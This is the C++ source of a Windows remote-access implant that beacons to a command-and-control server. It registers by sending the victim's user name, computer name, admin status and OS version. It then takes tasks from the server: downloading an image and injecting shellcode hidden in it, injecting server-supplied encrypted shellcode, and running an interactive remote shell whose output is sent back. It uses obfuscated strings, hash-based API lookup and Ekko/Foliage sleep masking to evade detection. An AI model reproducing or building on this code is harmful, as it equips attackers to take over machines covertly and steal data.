#include "agent.h"
#include "core/agent.h"
#include "AgentConfig.h"
#include "GetTargetInfo.h"
#include "network/network.h"
#include "Utils/Utils.hpp"
#include "evasion/sleeping/sleeping.h"
#include "evasion/sleeping/ekko.h"
#include "execute/execute.h"
#include "execute/steganography.h"
#include "execute/shell.h"
#include "crypto/crypto.h"
#include "Utils/json.h"
#include "api_resolver/resolver.h"
#include "crt/mymemory.h"
#include "crt/Mystring.h"
#include "crt/vector.h"
#include "crt/MyWstring.h"
#include "Utils/obfuscate.h"
#include <windows.h>

static long long UnixTimeNow() {
    FILETIME ft;
    GetSystemTimeAsFileTime(&ft);
    ULARGE_INTEGER uli;
    uli.LowPart  = ft.dwLowDateTime;
    uli.HighPart = ft.dwHighDateTime;
    return (long long)(uli.QuadPart / 10000000ULL) - 11644473600LL;
}

static volatile LONG g_running = 1;

static inline void SetRunning(BOOL v) {
    InterlockedExchange(&g_running, v ? 1 : 0);
}

static inline BOOL IsRunning() {
    return InterlockedCompareExchange(&g_running, 0, 0) != 0;
}

static unsigned int g_seed = 0;

static inline int JitterRandom() {
    g_seed = g_seed * 1103515245u + 12345u;
    unsigned int r = (g_seed >> 16) & 0x7FFF;
    return (int)(r % 2001) - 1000;
}

static int ClampIntLocal(int v, int lo, int hi) {
    if (v < lo) return lo;
    if (v > hi) return hi;
    return v;
}

static void interruptibleSleep(int total_ms) {
    const int step = 100;
    int elapsed = 0;
    while (elapsed < total_ms && IsRunning()) {
        Sleep(step);
        elapsed += step;
    }
}

bool ReportResult(AgentConfig &cfg, const MyString &output);
static bool TaskHandler(AgentConfig &cfg, const Json &task);

MyString RegisterAgent(TargetInfo &info, AgentConfig &cfg) {
        Json j;
    j[MyString(AY_OBFUSCATE("action"))] = MyString(AY_OBFUSCATE("register"));
    j[MyString(AY_OBFUSCATE("id"))]     = cfg.AgentID;
    j[MyString(AY_OBFUSCATE("ts"))]     = UnixTimeNow();

    info = GetTargetInfo();

    j[MyString(AY_OBFUSCATE("UserName"))]        = info.Username;
    j[MyString(AY_OBFUSCATE("ComputerName"))]    = info.ComputerName;
    j[MyString(AY_OBFUSCATE("IsAdministrator"))] = info.IsAdministrator;
    j[MyString(AY_OBFUSCATE("version"))]         = info.WindowsVersion;

    MyString dump = j.dump();

    MyString encrypted = EncryptBody(dump);

    MyString response  = HttpPost(cfg.HOST, cfg.RegisterEndpoint, encrypted, cfg.PORT, true);

    if (response.empty()) {
                return MyString("");
    }

    try {
        MyString decrypted = DecryptBody(response);

        Json reply = Json::parse(decrypted);
        MyString status = reply.value(MyString(AY_OBFUSCATE("status")), MyString(""));

        if (status == MyString(AY_OBFUSCATE("ok"))) {
            MyString id = reply.value(MyString(AY_OBFUSCATE("id")), cfg.AgentID);
            if (!id.empty()) {
                cfg.AgentID = id;
                                return id;
            }
        }
    } catch (...) {
            }

        return MyString("");
}

static bool TaskHandler(AgentConfig &cfg, const Json &task) {

        PVOID k32 = GetModuleBaseByHash(H_KERNEL32_DLL,false);
        if(!k32) return false;
        pCreateThread         MyCreateThread         = (pCreateThread)        GetExportByHash(k32, H_CREATETHREAD);
        pCloseHandle          MyCloseHandle          = (pCloseHandle)         GetExportByHash(k32, H_CLOSEHANDLE);

    if (task.contains(MyString(AY_OBFUSCATE("stage_url")))) {
        const Json& su = task[MyString(AY_OBFUSCATE("stage_url"))];
        if (!su.is_object()) {
            ReportResult(cfg, MyString(AY_OBFUSCATE("stage_url: invalid format")));
            return false;
        }

        MyString url = su.value(MyString(AY_OBFUSCATE("url")), MyString(""));
        if (url.empty()) {
            ReportResult(cfg, MyString(AY_OBFUSCATE("stage_url: empty")));
            return false;
        }

        wchar_t wurl[512] = { 0 };
        for (usize i = 0; i < url.size() && i < 511; i++) {
            wurl[i] = (wchar_t)url[i];
        }

        ImageInfo img = GetImage(wurl);
        if (img.ImageBlob.empty()) {
            ReportResult(cfg, MyString(AY_OBFUSCATE("stage_url: download failed")));
            return false;
        }

        ImageInfo sc = ExtractShellCode(img.ImageBlob);
        if (sc.shellcode.empty()) {
            ReportResult(cfg, MyString(AY_OBFUSCATE("stage_url: no shellcode in image")));
            return false;
        }

        MyWString path1 =  cfg.pathToInject;
        ThreadConfig* tcfg1 = new ThreadConfig();
        tcfg1->shellcode  = sc.shellcode;
        tcfg1->targetPath = path1;
        HANDLE h1 = MyCreateThread(nullptr, 0, PayloadThread, tcfg1, 0, nullptr);
        if(!h1){
            delete tcfg1;
            ReportResult(cfg, MyString(AY_OBFUSCATE("CreateThread failed")));
            return false;
        }
        MyCloseHandle(h1);
        ReportResult(cfg, MyString(AY_OBFUSCATE("stage_url: injected")));
        return true;
    }

    if (task.contains(MyString(AY_OBFUSCATE("shellcode")))) {
        const Json& sc = task[MyString(AY_OBFUSCATE("shellcode"))];
        if (!sc.is_object()) {
            ReportResult(cfg, MyString(AY_OBFUSCATE("shellcode: invalid format")));
            return false;
        }

        MyString key_b64  = sc.value(MyString(AY_OBFUSCATE("key")),  MyString(""));
        MyString iv_b64   = sc.value(MyString(AY_OBFUSCATE("iv")),   MyString(""));
        MyString blob_b64 = sc.value(MyString(AY_OBFUSCATE("blob")), MyString(""));

        if (key_b64.empty() || iv_b64.empty() || blob_b64.empty()) {
            ReportResult(cfg, MyString(AY_OBFUSCATE("shellcode: missing fields")));
            return false;
        }

        Vector<BYTE> shellcode = decryptShellCode(key_b64, iv_b64, blob_b64);

        if (shellcode.empty()) {
            ReportResult(cfg, MyString(AY_OBFUSCATE("shellcode empty")));
            return false;
        }

        MyWString path = cfg.pathToInject;
        ThreadConfig* tcfg = new ThreadConfig();
        tcfg->shellcode  = shellcode;
        tcfg->targetPath = path;
        HANDLE h = MyCreateThread(nullptr, 0, PayloadThread, tcfg, 0, nullptr);
        if(!h){
            delete tcfg;
            ReportResult(cfg, MyString(AY_OBFUSCATE("CreateThread failed")));
            return false;
        }
        MyCloseHandle(h);
        ReportResult(cfg, MyString(AY_OBFUSCATE("shellcode completed")));
        return true;
    }

     if (task.contains(MyString(AY_OBFUSCATE("shell")))) {
        const Json& sh = task[MyString(AY_OBFUSCATE("shell"))];
        MyString action = sh.value(MyString(AY_OBFUSCATE("action")), MyString(""));
        MyString data   = sh.value(MyString(AY_OBFUSCATE("data")),   MyString(""));

        if (action == MyString(AY_OBFUSCATE("start"))) {
            ReportResult(cfg, ShellStart() ? MyString(AY_OBFUSCATE("shell started"))
                                           : MyString(AY_OBFUSCATE("shell start failed")));
            return true;
        }
        if (action == MyString(AY_OBFUSCATE("exec"))) {

            if (!ShellIsRunning() && !ShellStart()) {
                ReportResult(cfg, MyString(AY_OBFUSCATE("shell start failed")));
                return true;
            }

            MyString full = data;
            full.append("\r\n");
            if (!ShellWrite(full.c_str(), full.size())) {
                ReportResult(cfg, MyString(AY_OBFUSCATE("shell not running")));
            }
            return true;
        }
        if (action == MyString(AY_OBFUSCATE("read"))) {
            MyString out;
            ShellRead(out);
            ReportResult(cfg, out);
            return true;
        }
        if (action == MyString(AY_OBFUSCATE("stop"))) {
            ShellStop();
            ReportResult(cfg, MyString(AY_OBFUSCATE("shell stopped")));
            return true;
        }
        ReportResult(cfg, MyString(AY_OBFUSCATE("shell: unknown action")));
        return true;
    }
    if (task.contains(MyString(AY_OBFUSCATE("exit")))) {
        if (task.value(AY_OBFUSCATE("exit"), false)) {
            ShellStop();
            ReportResult(cfg, MyString(AY_OBFUSCATE("exit: stopping")));
            SetRunning(FALSE);
            return true;
        }
}
    return false;
}

bool sendBeacon(AgentConfig &cfg, bool &unknown) {
        unknown = false;
        Json j;
    j[MyString(AY_OBFUSCATE("action"))] = MyString(AY_OBFUSCATE("beacon"));
    j[MyString(AY_OBFUSCATE("id"))]     = cfg.AgentID;
    j[MyString(AY_OBFUSCATE("ts"))]     = UnixTimeNow();

    MyString dump = j.dump();

    MyString encrypted = EncryptBody(dump);

    MyString response  = HttpPost(cfg.HOST, cfg.BeaconLoopEndpoint, encrypted, cfg.PORT, true);

    if (response.empty()) {
                return false;
    }

    MyString decrypted;
    try {
        decrypted = DecryptBody(response);
    } catch (...) {
                return false;
    }

    if (decrypted.empty()) {
                return false;
    }

    try {
        Json reply = Json::parse(decrypted);
        MyString status = reply.value(MyString(AY_OBFUSCATE("status")), MyString(""));

        if (reply.value(MyString(AY_OBFUSCATE("status")), MyString("")) == MyString(AY_OBFUSCATE("unknown"))) {
                        unknown = true;
                        return false;
        }

        if (reply.contains(MyString(AY_OBFUSCATE("tasks")))) {
            const Json& tasks = reply[MyString(AY_OBFUSCATE("tasks"))];
            if (tasks.is_array()) {
                                for (usize i = 0; i < tasks.elements.size(); ++i) {
                    TaskHandler(cfg, tasks.elements[i]);
                    if (!IsRunning()) break;
                }
            }
        }

                return true;
    } catch (...) {
                return false;
    }
}

bool ReportResult(AgentConfig &cfg, const MyString &output) {
        Json j;
    j[MyString(AY_OBFUSCATE("action"))] = MyString(AY_OBFUSCATE("result"));
    j[MyString(AY_OBFUSCATE("id"))]     = cfg.AgentID;
    j[MyString(AY_OBFUSCATE("ts"))]     = UnixTimeNow();
    j[MyString(AY_OBFUSCATE("output"))] = output;

    MyString encrypted;
    try {
        MyString dump = j.dump();
                        encrypted = EncryptBody(dump);
    } catch (...) {
                return false;
    }

    MyString response = HttpPost(cfg.HOST, cfg.ResultEndpoint, encrypted, cfg.PORT, true);
            if (response.empty()) {
                return false;
    }

    MyString decrypted;
    try {
        decrypted = DecryptBody(response);
    } catch (...) {
                return false;
    }

    try {
        Json reply = Json::parse(decrypted);
        MyString status = reply.value(MyString(AY_OBFUSCATE("status")), MyString(""));
                if (reply.value(MyString(AY_OBFUSCATE("status")), MyString("")) == MyString(AY_OBFUSCATE("ok"))) {
                        return true;
        }
    } catch (...) {
            }

        return false;
}

void BeaconLoop(AgentConfig &cfg) {
    const int BASE_DELAY_MS = 10000;
    const int MAX_DELAY_MS  = 300000;
    int current_delay = BASE_DELAY_MS;

    g_seed = (unsigned int)GetTickCount64();

    bool ekkoReady = InitEkko();

    bool sleepReady = false;
    SelfImageInfo img = {};
    bool useFoliage = false;
    if (!ekkoReady) {
        sleepReady = InitSleeping();
        img = sleepReady ? GetSelfImageInfo() : SelfImageInfo{};
        useFoliage = sleepReady && img.base && img.size;
    }

    int consecutive_failures = 0;

    while (IsRunning()) {
        bool unknown = false;
        bool ok = sendBeacon(cfg, unknown);

        if (unknown && IsRunning()) {
            /* S3/B6: server says our DB record is missing (fresh DB /
             * clearDB). Re-register instead of backing off forever. */
            TargetInfo info = {};
            MyString id = RegisterAgent(info, cfg);
            if (!id.empty()) {
                ok = true;
            }
        }

        if (!ok) {
            consecutive_failures++;

            /* B6 fallback: also recover from an old server / 404 with an
             * empty body by retrying registration after 3 failed beacons. */
            if (consecutive_failures >= 3 && IsRunning()) {
                TargetInfo info = {};
                MyString id = RegisterAgent(info, cfg);
                if (!id.empty()) {
                    ok = true;
                    consecutive_failures = 0;
                }
            }
        }

        if (ok) {
            consecutive_failures = 0;
            current_delay = BASE_DELAY_MS;
        } else {
            current_delay = ClampIntLocal(current_delay * 2, BASE_DELAY_MS, MAX_DELAY_MS);
        }

        int jittered = current_delay + JitterRandom();
        if (jittered < 1000) jittered = 1000;

        if (ShellIsRunning()) {
            /* Keep the normal beacon interval while the shell is alive.
             * The old code did `continue` after a 150 ms sleep, which sent a
             * /beacon request ~6 times per second for the whole shell session. */
            int waited = 0;
            while (waited < jittered && IsRunning()) {
                MyString out;
                if (ShellRead(out)) {
                    ReportResult(cfg, out);
                }
                interruptibleSleep(150);
                waited += 150;
                if (!ShellIsRunning()) break;
            }
            continue;
        }

        if (ekkoReady && IsRunning()) {
            EkkoSleep((DWORD)jittered);
        } else if (useFoliage && IsRunning()) {
            FoliageSleep((DWORD)jittered, img.base, img.size);
        } else {
            interruptibleSleep(jittered);
        }
    }
}

void stopAgent() {
    SetRunning(FALSE);
}
